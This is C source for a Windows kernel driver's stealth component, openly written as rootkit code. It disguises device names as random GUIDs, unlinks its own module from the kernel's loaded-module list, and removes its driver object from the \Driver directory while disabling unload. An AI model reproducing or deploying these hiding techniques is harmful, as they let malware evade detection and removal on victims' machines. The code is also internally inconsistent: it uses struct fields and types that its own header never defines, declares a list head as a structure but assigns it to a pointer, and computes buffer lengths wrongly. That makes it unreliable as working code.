#ifndef _STEALTH_DEFINITIONS_H
#define _STEALTH_DEFINITIONS_H

typedef struct _PLDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    CHAR FullDllName[260];
    UCHAR BaseDllName[15];
    ULONG SizeOfImage;
    ULONG EntryPoint;
    ULONG FullDllNameLength;
    ULONG BaseDllNameLength;
    ULONG BaseAddress;
    ULONG DigitalSignature;
    ULONG LoadCount;
    ULONG LoadNumber;
} PLDR_DATA_TABLE_ENTRY, *PPLDR_DATA_TABLE_ENTRY;

extern LIST_ENTRY PsLoadedModuleList;

#define LDR_REMOVE_ENTRY_LIST(List, Entry) RemoveEntryList(&(Entry)->InLoadOrderLinks)

#endif

#include "stealth.h"

UNICODE_STRING g_DeviceName, g_SymLink, g_DeviceBase;
static WCHAR s_devBuf[64], s_linkBuf[64], s_baseBuf[48];
static ULONG s_rng;

static ULONG StNib(VOID) { s_rng = s_rng * 1103515245u + 12345u; return (s_rng >> 16) & 0xFu; }
static WCHAR StHex(ULONG v) { return (WCHAR)(v < 10 ? L'0' + v : L'A' + (v - 10)); }

NTSTATUS StInitNames(VOID)
{
    static const UCHAR g[] = { 8, 4, 4, 4, 12 };
    ULONG pos = 0, k;
    s_rng = BUILD_SEED;

    RtlCopyMemory(s_devBuf, L"\\Device\\{", 9 * sizeof(WCHAR));
    pos = 9;
    for (k = 0; k < RTL_NUMBER_OF(g); k++) {
        ULONG i;
        if (k) s_devBuf[pos++] = L'-';
        for (i = 0; i < g[k]; i++) s_devBuf[pos++] = StHex(StNib());
    }
    s_devBuf[pos++] = L'}';
    s_devBuf[pos] = 0;

    RtlCopyMemory(s_baseBuf, s_devBuf + 9, (pos - 10) * sizeof(WCHAR));
    s_baseBuf[pos - 10] = 0;

    RtlCopyMemory(s_linkBuf, L"\\??\\{", 4 * sizeof(WCHAR));
    RtlCopyMemory(s_linkBuf + 4, s_baseBuf, (pos - 9) * sizeof(WCHAR));
    s_linkBuf[4 + (pos - 10) + 1] = 0;

    RtlInitUnicodeString(&g_DeviceName, s_devBuf);
    RtlInitUnicodeString(&g_SymLink, s_linkBuf);
    RtlInitUnicodeString(&g_DeviceBase, s_baseBuf);
    return STATUS_SUCCESS;
}

VOID StHideModule(PVOID ImageBase)
{
    PLIST_ENTRY head = PsLoadedModuleList, cur;
    if (!head) return;
    for (cur = head->Flink; cur && cur != head; cur = cur->Flink) {
        PLDR_DATA_TABLE_ENTRY e = CONTAINING_RECORD(cur, LDR_DATA_TABLE_ENTRY, InLoadOrderLinks);
        if (e->DllBase == ImageBase) {
            __try {
                RemoveEntryList(&e->InLoadOrderLinks);
                RemoveEntryList(&e->InMemoryOrderLinks);
                RemoveEntryList(&e->InInitializationOrderLinks);
            } __except (EXCEPTION_EXECUTE_HANDLER) { }
            return;
        }
    }
}

typedef struct _ST_ODIR_ENTRY { struct _ST_ODIR_ENTRY *ChainLink; PVOID Object; ULONG HashValue; } ST_ODIR_ENTRY, *PST_ODIR_ENTRY;
typedef struct _ST_ODIR { PST_ODIR_ENTRY HashBuckets[37]; } ST_ODIR, *PST_ODIR;
typedef struct _ST_OHDR_NAME { PVOID Directory; UNICODE_STRING Name; ULONG Ref, Reserved; } ST_OHDR_NAME, *PST_OHDR_NAME;

VOID StHideDriverObject(PDRIVER_OBJECT DriverObject)
{
    UNICODE_STRING dn;
    OBJECT_ATTRIBUTES oa;
    HANDLE h = NULL;
    PVOID dir = NULL;
    PST_ODIR od;
    ULONG b;

    RtlInitUnicodeString(&dn, L"\\Driver");
    InitializeObjectAttributes(&oa, &dn, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    if (!NT_SUCCESS(ObOpenObjectByName(&oa, NULL, KernelMode, NULL, GENERIC_READ, NULL, &h))) return;
    if (!NT_SUCCESS(ObReferenceObjectByHandle(h, 0, NULL, KernelMode, &dir, NULL))) { ZwClose(h); return; }
    ZwClose(h);

    __try {
        od = (PST_ODIR)dir;
        for (b = 0; b < 37; b++) {
            PST_ODIR_ENTRY *link = &od->HashBuckets[b];
            while (*link) {
                PST_ODIR_ENTRY e = *link;
                PST_OHDR_NAME ni = (PST_OHDR_NAME)((PUCHAR)e->Object - sizeof(ST_OHDR_NAME));
                if (ni->Name.Buffer && ni->Name.Length == g_DeviceBase.Length &&
                    RtlEqualUnicodeString(&ni->Name, &g_DeviceBase, TRUE)) {
                    *link = e->ChainLink;
                    DriverObject->DriverUnload = NULL;
                    goto done;
                }
                link = &e->ChainLink;
            }
        }
    } __except (EXCEPTION_EXECUTE_HANDLER) { }
done:
    ObDereferenceObject(dir);
}


